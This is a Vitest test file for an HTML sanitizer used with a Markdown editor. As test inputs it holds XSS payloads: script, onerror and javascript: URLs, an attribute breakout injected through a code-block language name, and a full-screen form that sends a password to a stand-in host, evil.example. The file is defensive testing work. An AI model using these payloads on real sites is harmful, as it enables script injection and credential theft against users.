import { describe, expect, it } from 'vitest'

import { sanitizeHtml } from '@/utils/sanitizeHtml'

describe('sanitizeHtml', () => {
  it('returns an empty string for missing input', () => {
    expect(sanitizeHtml(null)).toBe('')
    expect(sanitizeHtml(undefined)).toBe('')
  })

  it('keeps ordinary formatting', () => {
    const html =
      '<p><strong>bold</strong> <a href="https://example.com">x</a></p>'
    expect(sanitizeHtml(html)).toBe(html)
  })

  it('removes scripts, event handlers and javascript: URLs', () => {
    const html = sanitizeHtml(
      '<script>alert(1)</script><img src="x" onerror="alert(1)">' +
        '<a href="javascript:alert(1)">x</a>',
    )
    expect(html).not.toContain('<script')
    expect(html).not.toContain('onerror')
    expect(html).not.toContain('javascript:')
  })

  it('neutralizes markup injected through a code block language', () => {
    const language = 'x"><details/open/ontoggle=alert(1)>'
    const html = sanitizeHtml(
      `<pre><code class="language-${language}" language=${language}>SAFE</code></pre>`,
    )
    expect(html).not.toContain('ontoggle')
    expect(html).toContain('SAFE')
  })

  it('removes style elements, inline styles and forms', () => {
    const html = sanitizeHtml(
      '<p>text</p><style>nav{display:none}</style>' +
        '<div style="position:fixed;inset:0">' +
        '<form action="https://evil.example/collect">' +
        '<input type="password"></form></div>',
    )
    expect(html).not.toContain('<style')
    expect(html).not.toContain('style=')
    expect(html).not.toContain('<form')
    expect(html).not.toContain('evil.example')
  })

  it('keeps the markup md-editor-v3 relies on', () => {
    const lineNumbers =
      '<span rn-wrapper="" aria-hidden="true"><span></span></span>'
    const taskItem =
      '<input class="task-list-item-checkbox" disabled="" type="checkbox">'
    expect(sanitizeHtml(lineNumbers)).toContain('rn-wrapper')
    expect(sanitizeHtml(taskItem)).toContain('task-list-item-checkbox')
  })
})
